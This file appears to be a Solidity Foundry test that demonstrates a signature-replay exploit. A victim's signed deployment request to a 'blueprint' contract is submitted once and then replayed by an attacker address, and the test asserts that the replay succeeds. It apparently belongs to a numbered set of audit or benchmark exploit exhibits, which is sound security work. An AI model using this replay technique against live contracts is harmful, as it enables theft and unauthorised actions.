// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_394_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = keccak256("replay-project");
        string memory proposal = "proposal-data";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Legitimate relayer submits the victim's signed deployment request
        vm.prank(attacker);
        bytes32 reqId1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, serverURL, sig);
        assertTrue(reqId1 != bytes32(0), "first submission failed");

        // Attacker replays the same signature with the same projectId
        bytes4 sel = bytes4(keccak256("createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)"));
        vm.prank(attacker);
        (bool success, ) = address(blueprint).call(
            abi.encodeWithSelector(sel, pid, proposal, serverURL, sig)
        );
        assertTrue(success, "replay should succeed");
    }
}
